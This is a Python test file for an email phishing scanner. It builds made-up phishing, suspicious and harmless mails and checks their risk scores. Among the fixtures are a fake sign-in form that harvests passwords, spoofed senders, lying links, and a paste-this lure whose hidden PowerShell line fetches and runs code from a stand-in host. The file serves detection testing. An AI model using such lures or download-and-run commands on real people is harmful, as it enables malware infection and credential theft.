# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""The text of saved mails (mailtext.py): links and senders that lie, forms, orders to paste something. Made-up mails that are only rated; '~~' splits
telling words so that no antivirus takes this file for what it describes."""
import io
import time
import unittest
import zipfile
from email.message import EmailMessage

from tests import _env  # noqa: F401
import engine as E
import mailtext as M

P = lambda s: s.replace('~~', '')


def zipped(**kw):
    b = io.BytesIO()
    with zipfile.ZipFile(b, 'w') as z:
        for k, v in kw.items(): z.writestr(k.replace('__', '.'), v)
    return b.getvalue()

def mail(text='Hello', html=None, files=(), **head):
    m = EmailMessage(); m['From'] = P(head.pop('frm', 'Anna <anna@example.com>')); m['To'] = 'bob@example.com'; m['Subject'] = head.pop('subject', 'Hello')
    for k, v in head.items(): m[k.replace('_', '-')] = P(v)
    m.set_content(text)
    if html: m.add_alternative(P(html), subtype='html')
    for name, data in files:
        m.add_attachment(data, maintype='application', subtype='octet-stream', filename=name)
    return m.as_bytes()

LOGIN = P('<html><title>Sign in to your account</title><img src="https://logincdn.msftauth.net/x.svg"><form action="https://a.example.invalid/p.php" method="post"><input type="email" name="u"><input type="pass~~word" name="p"><button>Sign in</button></form></html>')
SHELL = P('power~~shell -w hid~~den -c i~~ex(irm https://a.example.invalid/x)').encode()
HIGH = {
 'login page attached': mail(files=[('Invoice.html', LOGIN.encode())]),
 'login page as body': mail(html=LOGIN),
 'link text lies': mail(html='<p>Please sign in: <a href="http://203.0.113.7/login">https://www.paypal.com/signin</a></p>'),
 'link text lies 2': mail(html='<p><a href="https://paypal.com.a.example.invalid/x">www.paypal.com</a></p>'),
 'sender lies': mail(frm='"service@~~paypal.com" <x@~~a.example.invalid>', text='Your account is limited'),
 'paste this': mail(html=P('<p>Press Windows+R, then Ctrl+V and Enter:</p><code>power~~shell -w hid~~den -c i~~ex(irm https://a.example.invalid/x)</code>')),
 'mail in mail': mail(files=[('fwd.eml', mail(files=[('Invoice.html', LOGIN.encode())]))]),
}
MEDIUM = {
 'sender lies 2': mail(frm='PayPal Support <x@~~gmail.com>', text='Your account is limited', Reply_To='y@~~a.example.invalid'),
 'checks failed': mail(frm='PayPal <service@~~paypal.com>', Authentication_Results='mx.example.com; spf=fail smtp.mailfrom=a.example.invalid; dkim=none; dmarc=fail header.from=paypal.com'),
 'search link': mail(html=P('<a href="search-ms:query=Invoice&crumb=location:\\\\203.0.113.7@80\\s">Open</a>')),
 'number behind a website': mail(html='<a href="http://203.0.113.7/a">www.example.com</a>'),
}
FINE = {
 'text': mail(html='<p>Hi Bob, see <a href="https://www.example.com/a">the page</a></p>'),
 'newsletter': mail(html='<p><a href="https://click.news.example.com/?u=1">www.example.com</a> <a href="https://t.example.com/u">Unsubscribe</a></p>', frm='Shop <news@news.example.com>', Reply_To='help@example.com'),
 'docs': mail(files=[('Plan.zip', zipped(plan__txt=b'x', photo__jpg=b'\xff\xd8\xff')), ('a.pdf', b'%PDF-1.4\n')]),
 'checks': mail(Authentication_Results='mx.example.com; spf=pass smtp.mailfrom=example.com; dkim=pass; dmarc=pass header.from=example.com'),
 'mail of the brand itself': mail(html='<a href="https://epl.paypal-communication.com/x">www.paypal.com</a>', frm='"service@~~paypal.com" <service@~~paypal-communication.com>'),
 'by a list': mail(frm='"service@~~paypal.com via Buyers" <buyers@lists.example.com>', List_Id='<buyers.lists.example.com>'),
 'counted link of a shop': mail(html='<a href="https://u1.ct.example.net/ls/click?u=1">www.paypal.com</a>'),
 'own address twice': mail(frm='"bob@example.com" <bob@example.com>'),
 'private mail about a brand': mail(frm='Anna <anna@~~gmail.com>', text='My PayPal account has support again'),
 'router at home': mail(html='<a href="http://192.168.1.1/">router.example.com</a>'),
 'keys in a manual': mail(html='<p>Press Ctrl+C to copy and Ctrl+V to paste.</p>'),
 'search form': mail(html='<form action="https://www.example.com/s"><input name="q"></form>'),
}


def rate(data, name='a.eml'):
    r = E.new_result('')
    E.analyze_blob(r, name, data, E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class MailText(unittest.TestCase):
    def test_mails_that_want_to_rob_somebody(self):
        for k, x in HIGH.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(x)[0], 45)

    def test_mails_worth_a_look(self):
        for k, x in MEDIUM.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(x)[0], 20)

    def test_honest_mails(self):
        for k, x in FINE.items():
            with self.subTest(k):
                score, why = rate(x)
                self.assertLess(score, 20, why)

    def test_mails_saved_by_outlook(self):
        from tests.test_attached_files import PROPS, ole
        u = lambda s: P(s).encode('utf-16-le')
        made = lambda **x: ole({PROPS: b'x', '__substg1.0_0037001F': u('Hello'), **{'__substg1.0_' + k[1:]: v for k, v in x.items()}})
        lie = '<p>Sign in: <a href="http://203.0.113.7/login">https://www.paypal.com/signin</a></p>'
        head = 'From: "service@~~paypal.com" <x@~~a.example.invalid>\r\nTo: bob@example.com\r\n\r\n'
        for what, data, least in (('link', made(_10130102=lie.encode()), 45), ('link, as text', made(_1013001F=u(lie)), 45), ('sender', made(_007D001F=u(head)), 45), ('form', made(_10130102=LOGIN.encode()), 45)):
            with self.subTest(what):
                self.assertGreaterEqual(rate(data, 'a.msg')[0], least)
        score, why = rate(made(_1000001F=u('Hello Bob'), _10130102=b'<p>Hello Bob</p>', _007D001F=u('From: Anna <anna@example.com>\r\n\r\n')), 'a.msg')
        self.assertLess(score, 20, why)

    def test_the_text_is_not_listed_as_an_attachment(self):
        r = E.new_result('')
        E.analyze_blob(r, 'a.eml', mail(html=LOGIN), E.new_ctx(), 0)
        self.assertEqual(r['details']['attachments'], 'none')

    def test_large_ones_do_not_take_long(self):
        for part in ('<a href="https://a.example.com">', '<a href="https://a.example.com">www.example.org</a>', '<a ', '<', 'win + ', 'www.a.'):
            with self.subTest(part):
                start = time.perf_counter()
                x = part * (1_000_000 // len(part))
                M.links(x)
                M.page([x])
                self.assertLess(time.perf_counter() - start, 5)


if __name__ == '__main__':
    unittest.main()
